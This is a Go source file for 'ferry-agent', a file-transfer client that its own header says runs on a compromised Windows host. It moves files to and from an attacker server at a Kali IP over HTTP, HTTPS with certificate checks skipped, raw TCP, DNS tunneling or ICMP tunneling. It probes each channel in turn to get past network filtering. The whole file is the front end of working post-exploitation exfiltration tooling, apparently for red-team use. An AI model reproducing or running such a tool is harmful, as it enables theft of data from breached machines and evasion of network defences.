// ferry-agent — file transfer agent (runs on compromised Windows host).
// Supports HTTP, HTTPS, TCP, DNS, ICMP transports with auto-probe fallback.
//
// Usage:
//   ferry-agent.exe --server <kali_ip> --proto <proto> <command> [args]
//
// Commands:
//   put <local_file> [remote_name]   upload file to ferry-srv
//   get <remote_name> [local_file]   download file from ferry-srv
//   ls                               list files on ferry-srv
//
// Protocols (--proto):
//   auto    try http → https → tcp → dns → icmp (default)
//   http    HTTP on --port (default 8080)
//   https   HTTPS on --port (default 8443), skips cert verification
//   tcp     raw TCP on --port (default 9090)
//   dns     DNS tunneling on --port (default 5353, sent to server directly)
//   icmp    ICMP echo tunneling (Windows: no admin needed)
package main

import (
	"flag"
	"fmt"
	"os"

	"go-ferry/internal/client"
)

func main() {
	var (
		server = flag.String("server", "", "ferry-srv IP address (required)")
		proto  = flag.String("proto", "auto", "Transport: auto|http|https|tcp|dns|icmp")
		port   = flag.Int("port", 0, "Override default port for chosen protocol")
	)
	flag.Parse()

	if *server == "" {
		fmt.Fprintln(os.Stderr, "[-] --server required")
		flag.Usage()
		os.Exit(1)
	}

	args := flag.Args()
	if len(args) == 0 {
		fmt.Fprintln(os.Stderr, "[-] command required: put|get|ls")
		os.Exit(1)
	}
	cmd := args[0]
	cmdArgs := args[1:]

	mover, err := buildMover(*server, *proto, *port)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[-] transport: %v\n", err)
		os.Exit(1)
	}
	defer mover.Close()

	switch cmd {
	case "put":
		if len(cmdArgs) == 0 {
			fmt.Fprintln(os.Stderr, "[-] put <local_file> [remote_name]")
			os.Exit(1)
		}
		localPath := cmdArgs[0]
		remoteName := ""
		if len(cmdArgs) > 1 {
			remoteName = cmdArgs[1]
		}
		if err := mover.Put(localPath, remoteName); err != nil {
			fmt.Fprintf(os.Stderr, "[-] put failed: %v\n", err)
			os.Exit(1)
		}
		fmt.Printf("[+] uploaded %s\n", localPath)

	case "get":
		if len(cmdArgs) == 0 {
			fmt.Fprintln(os.Stderr, "[-] get <remote_name> [local_file]")
			os.Exit(1)
		}
		remoteName := cmdArgs[0]
		localDest := ""
		if len(cmdArgs) > 1 {
			localDest = cmdArgs[1]
		}
		if err := mover.Get(remoteName, localDest); err != nil {
			fmt.Fprintf(os.Stderr, "[-] get failed: %v\n", err)
			os.Exit(1)
		}
		dst := localDest
		if dst == "" {
			dst = remoteName
		}
		fmt.Printf("[+] downloaded %s → %s\n", remoteName, dst)

	case "ls":
		names, err := mover.List()
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] ls failed: %v\n", err)
			os.Exit(1)
		}
		if len(names) == 0 {
			fmt.Println("  (no files)")
		}
		for _, n := range names {
			fmt.Println(" ", n)
		}

	default:
		fmt.Fprintf(os.Stderr, "[-] unknown command %q (use put|get|ls)\n", cmd)
		os.Exit(1)
	}
}

func buildMover(serverIP, proto string, portOverride int) (client.Mover, error) {
	// Default ports per protocol
	defPort := map[string]int{
		"http":  8080,
		"https": 8443,
		"tcp":   9090,
		"dns":   5353,
	}

	portFor := func(p string) int {
		if portOverride != 0 {
			return portOverride
		}
		if p, ok := defPort[p]; ok {
			return p
		}
		return 8080
	}

	addr := func(p string) string { return fmt.Sprintf("%s:%d", serverIP, portFor(p)) }

	switch proto {
	case "http":
		return client.NewHTTPClient(addr("http")), nil
	case "https":
		return client.NewHTTPSClient(addr("https")), nil
	case "tcp":
		return client.NewTCPClient(addr("tcp")), nil
	case "dns":
		return client.NewDNSClient(serverIP, portFor("dns")), nil
	case "icmp":
		return client.NewICMPClient(serverIP)
	case "auto":
		return probeTransports(serverIP, portFor, addr)
	default:
		return nil, fmt.Errorf("unknown protocol %q", proto)
	}
}

// probeTransports tries each transport in preference order, returning the first that works.
func probeTransports(serverIP string, portFor func(string) int, addr func(string) string) (client.Mover, error) {
	probes := []struct {
		name string
		fn   func() (client.Mover, error)
	}{
		{"http", func() (client.Mover, error) {
			m := client.NewHTTPClient(addr("http"))
			_, err := m.List()
			return m, err
		}},
		{"https", func() (client.Mover, error) {
			m := client.NewHTTPSClient(addr("https"))
			_, err := m.List()
			return m, err
		}},
		{"tcp", func() (client.Mover, error) {
			m := client.NewTCPClient(addr("tcp"))
			_, err := m.List()
			return m, err
		}},
		{"dns", func() (client.Mover, error) {
			m := client.NewDNSClient(serverIP, portFor("dns"))
			_, err := m.List()
			return m, err
		}},
		{"icmp", func() (client.Mover, error) {
			m, err := client.NewICMPClient(serverIP)
			if err != nil {
				return nil, err
			}
			_, err = m.List()
			return m, err
		}},
	}

	for _, p := range probes {
		m, err := p.fn()
		if err == nil {
			fmt.Printf("[*] using %s transport\n", p.name)
			return m, nil
		}
	}
	return nil, fmt.Errorf("all transports failed — check server is running and reachable")
}
